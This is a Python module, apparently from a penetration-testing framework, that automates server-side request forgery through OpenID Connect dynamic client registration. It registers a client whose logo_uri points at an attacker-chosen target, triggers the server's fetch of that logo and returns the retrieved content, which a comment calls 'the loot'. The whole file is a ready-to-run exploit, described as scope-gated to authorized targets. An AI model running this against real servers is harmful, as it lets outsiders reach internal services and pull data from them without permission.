"""SSRF via OpenID Connect dynamic client registration.

Many OIDC servers let anyone register a client (RFC 7591). If the server later
FETCHES a client metadata URL (commonly `logo_uri`) server-side, that URL is an
SSRF primitive. This automates: discover the registration endpoint, register a
client whose logo_uri points at the SSRF target, then trigger the fetch via
`/client/<id>/logo` and return what the server retrieved.

Authorized targets only. Scope-gated via SafeClient.
"""
from __future__ import annotations

import json
from dataclasses import dataclass

from core.config import RunContext
from core.http import SafeClient


@dataclass
class SSRFResult:
    registration_endpoint: str | None = None
    client_id: str | None = None
    fetched: str | None = None          # what the server retrieved (the loot)
    note: str = ""


class OIDCRegistrationSSRF:
    def __init__(self, ctx: RunContext, oauth_server: str):
        self.ctx = ctx
        self.oauth = oauth_server.rstrip("/")
        self.client = SafeClient(ctx)

    def close(self):
        self.client.close()

    def discover(self) -> str | None:
        r = self.client.get(f"{self.oauth}/.well-known/openid-configuration",
                            reason="oidc discovery")
        if r is None:
            return None
        try:
            return r.json().get("registration_endpoint")
        except Exception:
            return None

    def register(self, reg_endpoint: str, logo_uri: str,
                 redirect_uri: str = "https://example.com/cb") -> str | None:
        body = json.dumps({"redirect_uris": [redirect_uri], "logo_uri": logo_uri})
        r = self.client.post(reg_endpoint, content=body.encode(),
                             headers={"Content-Type": "application/json"},
                             reason="dynamic client registration")
        if r is None:
            return None
        try:
            return r.json().get("client_id")
        except Exception:
            return None

    def trigger(self, client_id: str) -> str | None:
        r = self.client.get(f"{self.oauth}/client/{client_id}/logo",
                            reason="trigger logo_uri SSRF fetch")
        return r.text if r is not None else None

    def run(self, ssrf_target: str) -> SSRFResult:
        res = SSRFResult()
        res.registration_endpoint = self.discover()
        if not res.registration_endpoint:
            res.note = "no registration_endpoint (server may not allow dynamic registration)"
            return res
        res.client_id = self.register(res.registration_endpoint, ssrf_target)
        if not res.client_id:
            res.note = "registration failed"
            return res
        res.fetched = self.trigger(res.client_id)
        res.note = "SSRF fetch complete" if res.fetched else "trigger returned nothing"
        return res
